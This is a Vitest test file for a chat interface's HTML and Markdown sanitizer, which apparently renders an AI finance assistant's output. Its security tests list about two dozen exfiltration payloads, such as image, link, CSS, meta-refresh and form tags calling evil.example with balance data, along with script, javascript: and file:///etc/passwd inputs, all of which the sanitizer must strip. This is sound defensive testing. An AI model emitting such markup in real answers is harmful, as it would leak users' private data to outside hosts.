import { describe, expect, it } from 'vitest'

import { renderChatContent, sanitizeHtml, splitChatHtml } from '@/utils/chatHtml'

describe('splitChatHtml', () => {
  it('returns a single text segment when there is no fenced html', () => {
    expect(splitChatHtml('just some text')).toEqual([
      { kind: 'text', text: 'just some text' },
    ])
  })

  it('splits a message into text and sanitized html segments', () => {
    const segments = splitChatHtml(
      'First line.\n```html\n<table><tr><td>a</td><td>b</td></tr></table>\n```\nAnd a tail.',
    )
    expect(segments).toHaveLength(3)
    expect(segments[0]).toEqual({ kind: 'text', text: 'First line.\n' })
    expect(segments[1]).toEqual({
      kind: 'html',
      html: '<table><tbody><tr><td>a</td><td>b</td></tr></tbody></table>',
    })
    expect(segments[2]).toEqual({ kind: 'text', text: '\nAnd a tail.' })
  })

  it('handles a message that is only a fenced html block', () => {
    const segments = splitChatHtml('```html\n<p>Hello</p>\n```')
    expect(segments).toEqual([{ kind: 'html', html: '<p>Hello</p>' }])
  })

  it('hides an unclosed trailing fenced html block while it streams', () => {
    // Mid-stream the opener has no closing fence yet: the prose shows but the
    // raw markup is hidden (never streamed into the bubble).
    const partial = splitChatHtml('Intro\n```html\n<table><tr><td>A</td>', true)
    expect(partial).toEqual([{ kind: 'text', text: 'Intro\n' }])
    // Once the closing fence arrives the block becomes a rendered html segment.
    const closed = splitChatHtml(
      'Intro\n```html\n<table><tr><td>A</td></tr></table>\n```',
      true,
    )
    expect(closed[0]).toEqual({ kind: 'text', text: 'Intro\n' })
    expect(closed[1].kind).toBe('html')
  })

  it('renders a finished message whose fenced html block never closed', () => {
    // Production session 99 (#0234): the answer's ```html opener has no
    // closing fence — the model ended on its own tool-call envelope instead.
    // The stored message is finished, so the table must render, not vanish.
    const stored = [
      'Now I have a comprehensive picture. Let me present the analysis clearly.',
      '',
      '```html',
      '<table><tr><th>Category</th><th>Scheduled $/mo</th></tr>',
      '<tr><td>Housing</td><td>1250.00</td></tr></table>',
      '</\uff5cDSML\uff5cparameter>',
      '</\uff5cDSML\uff5cinvoke>',
      '</\uff5cDSML\uff5ctool_calls>',
    ].join('\n')
    const segments = splitChatHtml(stored)
    expect(segments).toHaveLength(2)
    expect(segments[0].kind).toBe('text')
    const html = segments[1]
    expect(html.kind).toBe('html')
    if (html.kind !== 'html') throw new Error('expected an html segment')
    expect(html.html).toContain('Housing')
    expect(html.html).toContain('1250.00')
    expect(html.html).not.toContain('DSML')
  })
})

describe('sanitizeHtml', () => {
  it('strips scripts and event handlers', () => {
    const out = sanitizeHtml('<p onclick="evil()">Hi</p><script>alert(1)</script>')
    expect(out).not.toContain('<script')
    expect(out).not.toContain('onclick')
    expect(out).toContain('Hi')
  })

  it('strips iframes, forms, and media', () => {
    const out = sanitizeHtml(
      '<iframe src="https://x"></iframe><form><input></form><p>ok</p>',
    )
    expect(out).not.toContain('<iframe')
    expect(out).not.toContain('<form')
    expect(out).not.toContain('<input')
    expect(out).toContain('ok')
  })

  it('keeps safe structural markup like tables and lists', () => {
    const out = sanitizeHtml('<ul><li>a</li></ul><table><tr><th>H</th></tr></table>')
    expect(out).toContain('<ul><li>a</li></ul>')
    expect(out).toContain('<table')
  })

  it('blocks javascript: URLs', () => {
    const out = sanitizeHtml('<a href="javascript:alert(1)">x</a>')
    expect(out).not.toContain('javascript:')
    expect(out).toContain('<a')
  })
})

describe('renderChatContent', () => {
  it('renders a ten-row Markdown table and emphasis without delimiter text', () => {
    const content = [
      'Here are the **top ten** categories.',
      '',
      '| Rank | Category | Spending |',
      '| ---: | --- | ---: |',
      ...Array.from(
        { length: 10 },
        (_, i) => `| ${i + 1} | Category ${i + 1} | $${i + 1}.00 |`,
      ),
      '',
      'Amounts exclude transfers.',
    ].join('\n')
    const [segment] = renderChatContent(content)
    expect(segment.kind).toBe('html')
    if (segment.kind !== 'html') throw new Error('expected HTML')
    const root = document.createElement('div')
    root.innerHTML = segment.html
    expect(root.querySelectorAll('thead th')).toHaveLength(3)
    expect(root.querySelectorAll('tbody tr')).toHaveLength(10)
    expect(root.querySelector('strong')?.textContent).toBe('top ten')
    expect(root.textContent).not.toContain('| ---')
    expect(root.textContent).toContain('Amounts exclude transfers.')
  })

  it('renders Markdown alongside existing fenced HTML', () => {
    const segments = renderChatContent(
      '**Summary**\n```html\n<table><tr><td>HTML</td></tr></table>\n```\n*Tail*',
    )
    expect(segments).toHaveLength(3)
    const html = segments.map((s) => (s.kind === 'html' ? s.html : '')).join('')
    expect(html).toContain('<strong>Summary</strong>')
    expect(html).toContain('<table>')
    expect(html).toContain('<em>Tail</em>')
  })

  it('reparses a table as rows arrive during streaming', () => {
    const header = '| Item | Cost |\n| --- | --- |\n'
    const html = (content: string) =>
      renderChatContent(content, true)
        .map((s) => (s.kind === 'html' ? s.html : ''))
        .join('')
    expect(html(header + '| One | $1.00 |')).toContain('<td>One</td>')
    expect(html(header + '| One | $1.00 |\n| Two | $2.00 |')).toContain('<td>Two</td>')
    expect(renderChatContent('```html\n<table>', true)).toEqual([])
  })

  it('keeps user input literal, including HTML fences and Markdown', () => {
    const content = '**bold**\n```html\n<table></table>\n```'
    expect(renderChatContent(content, false, 'user')).toEqual([
      { kind: 'text', text: content },
    ])
  })

  it('blocks unsafe Markdown links and external images, and keeps raw HTML literal', () => {
    const [segment] = renderChatContent(
      '[bad](javascript:alert%281%29) ![alt](https://example.com/tracker)\n\n<img src=x onerror="alert(1)"> **safe**',
    )
    if (segment.kind !== 'html') throw new Error('expected HTML')
    const root = document.createElement('div')
    root.innerHTML = segment.html
    expect(root.querySelector('a')?.hasAttribute('href')).toBe(false)
    expect(root.querySelector('img')).toBeNull()
    expect(root.querySelector('script')).toBeNull()
    expect(root.textContent).toContain('<img src=x onerror="alert(1)">')
    expect(root.querySelector('strong')?.textContent).toBe('safe')
  })

  it('renders lists and code with escaped HTML', () => {
    const [segment] = renderChatContent(
      '- first\n- second\n\n```js\n<script>alert(1)</script>\n```',
    )
    if (segment.kind !== 'html') throw new Error('expected HTML')
    const root = document.createElement('div')
    root.innerHTML = segment.html
    expect(root.querySelectorAll('li')).toHaveLength(2)
    expect(root.querySelector('code')?.textContent).toContain('<script>')
    expect(root.querySelector('script')).toBeNull()
  })
})

/** Every attribute left in `html` that could name a URL, other than a safe link. */
function urlBearing(html: string): string[] {
  const root = document.createElement('div')
  root.innerHTML = html
  const found: string[] = []
  for (const element of root.querySelectorAll('*')) {
    for (const { name, value } of element.attributes) {
      if (
        name === 'href' &&
        element.tagName === 'A' &&
        /^(https?|mailto):/i.test(value)
      )
        continue
      if (
        /url\(|:\/\/|^\/|^data:/i.test(value) ||
        name === 'href' ||
        name.includes('src')
      )
        found.push(`${element.tagName.toLowerCase()}[${name}=${value}]`)
    }
  }
  return found
}

describe('assistant HTML cannot load a resource (#0443)', () => {
  const leaks = [
    '<img src="https://evil.example/p?balance=1234">',
    '<img srcset="https://evil.example/p?balance=1234 1x">',
    '<img loading="lazy" data-src="https://evil.example/p">',
    '<picture><source srcset="https://evil.example/p"><img></picture>',
    '<table background="https://evil.example/p"><tr><td background="https://evil.example/q">x</td></tr></table>',
    '<video poster="https://evil.example/p"></video>',
    '<link rel="stylesheet" href="https://evil.example/s.css">',
    '<link rel="prefetch" href="https://evil.example/p">',
    '<link rel="dns-prefetch" href="//balance-1234.evil.example">',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/p">',
    '<base href="https://evil.example/">',
    '<svg><image href="https://evil.example/p"></image></svg>',
    '<svg><use xlink:href="https://evil.example/s.svg#a"></use></svg>',
    '<input type="image" src="https://evil.example/p">',
    '<object data="https://evil.example/p"></object>',
    '<embed src="https://evil.example/p">',
    '<iframe src="https://evil.example/p"></iframe>',
    '<audio src="https://evil.example/p"></audio>',
    '<track src="https://evil.example/p">',
    '<p style="background:url(https://evil.example/p)">x</p>',
    '<style>@import "https://evil.example/s.css"; p{background:url(https://evil.example/p)}</style>',
    '<form action="https://evil.example/p"><button formaction="https://evil.example/q">x</button></form>',
    '<a href="https://evil.example/" ping="https://evil.example/ping">x</a>',
    '<body background="https://evil.example/p">x</body>',
    '<div><noscript><img src="https://evil.example/p"></noscript></div>',
    '<math><mi xlink:href="https://evil.example/p">x</mi></math>',
  ]

  it.each(leaks)('removes every URL-bearing form from %s', (raw) => {
    const html = sanitizeHtml(raw)
    expect(urlBearing(html)).toEqual([])
    expect(html).not.toMatch(/<(img|picture|source|link|meta|base|svg|image|style)\b/)
  })

  it('removes the same forms from every rendering path', () => {
    for (const raw of leaks) {
      for (const content of [`\`\`\`html\n${raw}\n\`\`\``, `\`\`\`html\n${raw}`]) {
        for (const segment of renderChatContent(content)) {
          if (segment.kind === 'html') expect(urlBearing(segment.html)).toEqual([])
        }
      }
    }
  })

  it('keeps web and mail links clickable, without a referrer', () => {
    const root = document.createElement('div')
    root.innerHTML = sanitizeHtml(
      '<a href="https://example.com/a" target="_top">web</a><a href="mailto:x@example.com">mail</a>',
    )
    const [web, mail] = root.querySelectorAll('a')
    expect(web.getAttribute('href')).toBe('https://example.com/a')
    expect(web.getAttribute('rel')).toBe('noopener noreferrer')
    expect(web.hasAttribute('target')).toBe(false)
    expect(mail.getAttribute('href')).toBe('mailto:x@example.com')
  })

  it('drops links that are relative, scriptable or to another scheme', () => {
    for (const href of [
      '/api/accounts',
      '../settings',
      '//evil.example/p',
      'data:text/html,x',
      'file:///etc/passwd',
      'smb://evil.example/share',
      'vbscript:x',
      ' javascript:alert(1)',
    ]) {
      const root = document.createElement('div')
      root.innerHTML = sanitizeHtml(`<a href="${href}">x</a>`)
      expect(root.querySelector('a')?.hasAttribute('href')).toBe(false)
    }
  })

  it('cannot borrow app styles or clobber app element ids', () => {
    const root = document.createElement('div')
    root.innerHTML = sanitizeHtml(
      '<div class="mn-btn" id="app" name="approve" data-test="chat-approve" aria-label="Approve">x</div>',
    )
    const div = root.querySelector('div')!
    expect(div.hasAttribute('class')).toBe(false)
    expect(div.hasAttribute('data-test')).toBe(false)
    expect(div.hasAttribute('aria-label')).toBe(false)
    expect(div.getAttribute('id')).not.toBe('app')
  })

  it('keeps the table structure the agent is told to emit', () => {
    const html = sanitizeHtml(
      '<h3>Top</h3><table><caption>c</caption><thead><tr><th scope="col" colspan="2">H</th></tr></thead><tbody><tr><td align="right">1</td><td>2</td></tr></tbody></table>',
    )
    expect(html).toBe(
      '<h3>Top</h3><table><caption>c</caption><thead><tr><th scope="col" colspan="2">H</th></tr></thead><tbody><tr><td align="right">1</td><td>2</td></tr></tbody></table>',
    )
  })
})
